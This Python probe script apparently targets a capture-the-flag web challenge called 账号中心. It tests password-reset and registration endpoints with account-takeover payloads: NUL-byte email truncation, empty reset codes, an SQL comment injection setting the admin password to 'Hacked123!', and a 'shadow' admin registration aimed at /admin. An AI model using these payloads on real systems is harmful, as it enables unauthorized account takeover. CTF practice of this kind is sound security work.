"""One-shot probe battery for the 账号中心 challenge (report-only, no guessing bombs)."""
from __future__ import annotations

import os

import re
import sys
import time
import uuid

import httpx

T = os.environ.get("ACCT_URL", "https://80-b36fd4fd-0611-4fe5-b079-10c771157ae9.challenge.ctfplus.cn").rstrip("/")


def client() -> httpx.Client:
    return httpx.Client(timeout=20, trust_env=False, verify=False)


def show(label: str, r: httpx.Response | None, extra: str = "") -> None:
    if r is None:
        print(f"{label:44} ERR")
        return
    body = re.sub(r"\s+", " ", r.text)
    print(f"{label:44} {r.status_code} {extra} {body[:110]}")


def main() -> int:
    c = client()
    tag = uuid.uuid4().hex[:8]
    email = f"probe{tag}@account.local"
    pw = "Probe123!"
    show("register", c.post(f"{T}/register", data={"email": email, "password": pw}))
    show("login", c.post(f"{T}/login", data={"email": email, "password": pw}),
         c.get(f"{T}/login").headers.get("location", ""))

    prof = c.get(f"{T}/profile")
    print("profile html:", re.sub(r"\s+", " ", prof.text)[:400])
    print("profile comments:", re.findall(r"<!--(.*?)-->", prof.text, re.S)[:5])

    home = c.get(f"{T}/")
    print("home comments:", re.findall(r"<!--(.*?)-->", home.text, re.S)[:5])
    print("home script:", re.findall(r"<script[^>]*>(.*?)</script>", home.text, re.S)[:2])

    # 1) does /forgot leak the code anywhere visible to the requester?
    show("forgot(admin)", c.post(f"{T}/forgot", data={"email": "admin@account.local"}))
    after = c.get(f"{T}/profile")
    digits = re.findall(r"\b\d{4,8}\b", re.sub(r"<[^>]+>", " ", after.text))
    print("profile digits after forgot:", digits)
    exp = c.get(f"{T}/export")
    print("export after forgot:", exp.content[:60])

    # 2) does /reset truncate the email at NUL? (try to reset admin with no code)
    for label, body in [
        ("reset admin+NUL code empty", {"email": "admin@account.local\x00zz", "code": "", "password": "Hacked123!"}),
        ("reset admin+NUL code 0", {"email": "admin@account.local\x00zz", "code": "0", "password": "Hacked123!"}),
        ("reset admin code empty", {"email": "admin@account.local", "code": "", "password": "Hacked123!"}),
        ("reset admin' -- NUL", {"email": "admin@account.local' -- \x00zz", "code": "", "password": "Hacked123!"}),
    ]:
        show(label, c.post(f"{T}/reset", data=body))

    # 3) comment banners / headers that might carry hints
    for path in ["/", "/login", "/register", "/forgot", "/reset", "/profile"]:
        r = c.get(f"{T}{path}")
        hdr = {k: v for k, v in r.headers.items() if k.lower().startswith(("x-", "server"))}
        print(f"headers {path:10} {hdr}")

    # 4) can we still reach the admin page with the shadow account?
    s = client()
    s.post(f"{T}/register", data={"email": "admin\x00@account.local", "password": pw})
    l = s.post(f"{T}/login", data={"email": "admin\x00@account.local", "password": pw})
    show("shadow login", l)
    show("shadow /admin", s.get(f"{T}/admin"))
    ts = time.strftime("%H:%M:%S")
    print("probe done at", ts)
    return 0


if __name__ == "__main__":
    sys.exit(main())

